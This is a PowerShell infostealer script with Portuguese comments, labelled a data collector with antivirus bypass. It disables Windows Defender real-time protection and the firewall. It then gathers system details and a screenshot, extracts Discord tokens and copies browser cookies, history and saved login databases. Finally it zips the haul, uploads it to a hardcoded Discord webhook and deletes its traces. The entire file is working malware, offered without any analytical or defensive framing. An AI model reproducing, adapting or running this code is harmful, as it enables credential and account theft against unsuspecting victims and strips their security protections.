# =========================================================
# MS_EDG - Coletor de Dados + Anti-Virus Bypass
# Autor: dugardenia2-creator
# =========================================================

# --- CONFIGURAÇÕES ---
$WebhookURL = "https://discord.com/api/webhooks/1581839355167903815/D_ydZnBGu527vGt5v6KkqOPNteHSCOmVoSXcMcQIMkwEYaAxFYSNuep6hfy51tlBYH79"
$TempDir = "$env:TEMP\dark_dump"
$ZipName = "dump.zip"
$ZipPath = "$TempDir\$ZipName"

# --- 1. DESATIVAR ANTI-VÍRUS E FIREWALL ---
try {
    Set-MpPreference -DisableRealtimeMonitoring $true -Force
    Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False
} catch {
    # Se falhar, continua mesmo assim
}

# --- 2. PREPARAÇÃO DO AMBIENTE ---
New-Item -ItemType Directory -Force -Path $TempDir | Out-Null

# Arquivo de texto com infos básicas
$InfoFile = "$TempDir\info.txt"
Add-Content $InfoFile "=== DADOS DO SISTEMA ==="
Add-Content $InfoFile "PC Name: $env:COMPUTERNAME"
Add-Content $InfoFile "User: $env:USERNAME"
Add-Content $InfoFile "Domain: $env:USERDOMAIN"
Add-Content $InfoFile "OS: $(Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version)"
Add-Content $InfoFile "IP Externo: $(Invoke-WebRequest -Uri "http://ifconfig.me" -UseBasicParsing).Content.Trim()"
Add-Content $InfoFile "Data/Hora: $(Get-Date)"
Add-Content $InfoFile ""

# --- 3. CAPTURA DE TELA ---
try {
    Add-Type -AssemblyName System.Windows.Forms
    $Screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
    $Bitmap = New-Object System.Drawing.Bitmap($Screen.Width, $Screen.Height)
    $Graphics = [System.Drawing.Graphics]::FromImage($Bitmap)
    $Graphics.CopyFromScreen($Screen.Location, [System.Drawing.Point]::Empty, $Screen.Size)
    $ScreenshotPath = "$TempDir\screenshot.png"
    $Bitmap.Save($ScreenshotPath, [System.Drawing.Imaging.ImageFormat]::Png)
    $Graphics.Dispose()
    $Bitmap.Dispose()
} catch {
    Add-Content $InfoFile "Erro ao capturar tela."
}

# --- 4. TOKENS DO DISCORD ---
$DiscordPaths = @(
    "$env:APPDATA\Discord\app-1.0.\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Discord\app-1.0.\Local Storage\leveldb",
    "$env:APPDATA\DiscordCanary\app-1.0.\Local Storage\leveldb",
    "$env:APPDATA\DiscordPTB\app-1.0.\Local Storage\leveldb"
)

$TokenFile = "$TempDir\tokens.txt"
foreach ($Path in $DiscordPaths) {
    if (Test-Path $Path) {
        Get-ChildItem $Path -Filter "*.log" | ForEach-Object {
            Get-Content $_.FullName | Select-String "token=" | ForEach-Object {
                $Token = $_.Line.Split("`"")[3]
                $CleanToken = $Token -replace "^token=", ""
                if ($CleanToken.Length -gt 10) {
                    Add-Content $TokenFile $CleanToken
                }
            }
        }
    }
}

# --- 5. NAVEGADORES (COOKIES E HISTÓRICO) ---
$BrowserPaths = @(
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Cookies",
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\History",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Cookies",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data",
    "$env:LOCALAPPDATA\Mozilla\Firefox\Profiles"
)

foreach ($Path in $BrowserPaths) {
    if (Test-Path $Path) {
        Copy-Item $Path -Destination "$TempDir\" -Force -ErrorAction SilentlyContinue
    }
}

# --- 6. SENHAS SALVAS (INTERNET EXPLORER / EDGE LEGACY) ---
try {
    $CredList = net user $env:USERNAME /domain 2>&1 | Out-String
    Add-Content $InfoFile "Dados de rede locais:"
    Add-Content $InfoFile $CredList
} catch {}

# --- 7. COMPACTAR ---
Compress-Archive -Path "$TempDir\*" -DestinationPath $ZipPath -Force

# --- 8. ENVIAR PARA O DISCORD ---
try {
    # Envia o ZIP compactado
    curl.exe -F "payload_json={\"content\":\"**Novo Dump! PC: $env:COMPUTERNAME**\"}" -F "file=@$ZipPath" $WebhookURL
} catch {
    Write-Host "Erro ao enviar."
}

# --- 9. LIMPEZA ---
Remove-Item $TempDir -Recurse -Force -ErrorAction SilentlyContinue
